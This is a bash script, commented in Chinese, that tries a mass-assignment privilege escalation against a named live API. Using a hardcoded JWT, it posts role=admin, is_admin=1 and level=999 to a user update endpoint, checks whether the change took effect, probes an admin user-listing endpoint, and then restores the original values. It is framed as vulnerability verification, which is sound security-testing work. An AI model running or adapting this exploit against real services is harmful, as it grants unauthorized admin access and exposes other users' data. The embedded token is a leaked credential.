#!/bin/bash
# 验证权限提升

API_BASE="https://jhapi.baimaojianghu.com"
TOKEN="eyJ0eXAiOiJKV1QiLCJhbGciOiJIUzI1NiJ9.eyJpc3MiOiJqaWFuZ2h1IiwiYXVkIjoiYXBwIiwiaWF0IjoxNzczMjE5MDY2LCJuYmYiOjE3NzMyMTkwNjYsImV4cCI6MTc3MzgyMzg2NiwidWlkIjo4ODg4fQ.jJHbt5uq3GPt4wa03JzhQKoEWkAlZGayN8Vrp-kssgY"

echo "=== 权限提升验证 ==="
echo ""

# 获取当前资料
echo "[步骤1] 获取当前用户资料"
current=$(curl -s "$API_BASE/index.php/index/user/profile" \
  -H "token: $TOKEN")

echo "当前资料:"
echo "$current" | jq '.'
echo ""

# 提取关键字段
uid=$(echo "$current" | jq -r '.data.id')
role=$(echo "$current" | jq -r '.data.role // "null"')
level=$(echo "$current" | jq -r '.data.level')
is_admin=$(echo "$current" | jq -r '.data.is_admin // "null"')

echo "UID: $uid"
echo "Role: $role"
echo "Level: $level"
echo "Is Admin: $is_admin"
echo ""

# 尝试提升为管理员
echo "[步骤2] 尝试提升权限"
echo ""

echo "测试: 设置 role=admin, is_admin=1, level=999"

update_result=$(curl -s "$API_BASE/index.php/index/user/update" \
  -H "token: $TOKEN" \
  -H "Content-Type: application/json" \
  -d '{"role":"admin","is_admin":1,"level":999}')

echo "更新响应:"
echo "$update_result" | jq '.'
echo ""

if echo "$update_result" | jq -e '.code == 0' >/dev/null 2>&1; then
  echo "✓ 更新请求成功"
  echo ""
  
  # 重新获取资料
  echo "[步骤3] 验证权限是否提升"
  
  new_profile=$(curl -s "$API_BASE/index.php/index/user/profile" \
    -H "token: $TOKEN")
  
  echo "新资料:"
  echo "$new_profile" | jq '.'
  echo ""
  
  new_role=$(echo "$new_profile" | jq -r '.data.role // "null"')
  new_level=$(echo "$new_profile" | jq -r '.data.level')
  new_is_admin=$(echo "$new_profile" | jq -r '.data.is_admin // "null"')
  
  echo "对比:"
  echo "  Role: $role → $new_role"
  echo "  Level: $level → $new_level"
  echo "  Is Admin: $is_admin → $new_is_admin"
  echo ""
  
  if [[ "$new_role" == "admin" ]] || [[ "$new_is_admin" == "1" ]] || [[ "$new_level" == "999" ]]; then
    echo "🚨🚨🚨 权限提升成功！"
    echo ""
    echo "CVSS: 9.8 (Critical)"
    echo "影响: 普通用户可以提升为管理员"
    echo ""
    
    # 测试管理员权限
    echo "[步骤4] 测试管理员权限"
    echo ""
    
    # 尝试访问管理员接口
    admin_test=$(curl -s "$API_BASE/index.php/index/admin/users" \
      -H "token: $TOKEN")
    
    if echo "$admin_test" | jq -e '.code == 0' >/dev/null 2>&1; then
      echo "🚨 可以访问管理员接口！"
      echo "$admin_test" | jq '.'
    else
      echo "✗ 管理员接口仍然无法访问"
      echo "虽然字段被修改，但权限验证可能在其他地方"
    fi
  else
    echo "✓ 权限未提升（字段被接受但未生效）"
  fi
  
  # 还原
  echo ""
  echo "[步骤5] 还原原始值"
  
  restore=$(curl -s "$API_BASE/index.php/index/user/update" \
    -H "token: $TOKEN" \
    -H "Content-Type: application/json" \
    -d "{\"role\":null,\"is_admin\":0,\"level\":$level}")
  
  echo "✓ 已还原"
else
  echo "✗ 更新请求失败"
fi

echo ""
echo "=== 验证完成 ==="
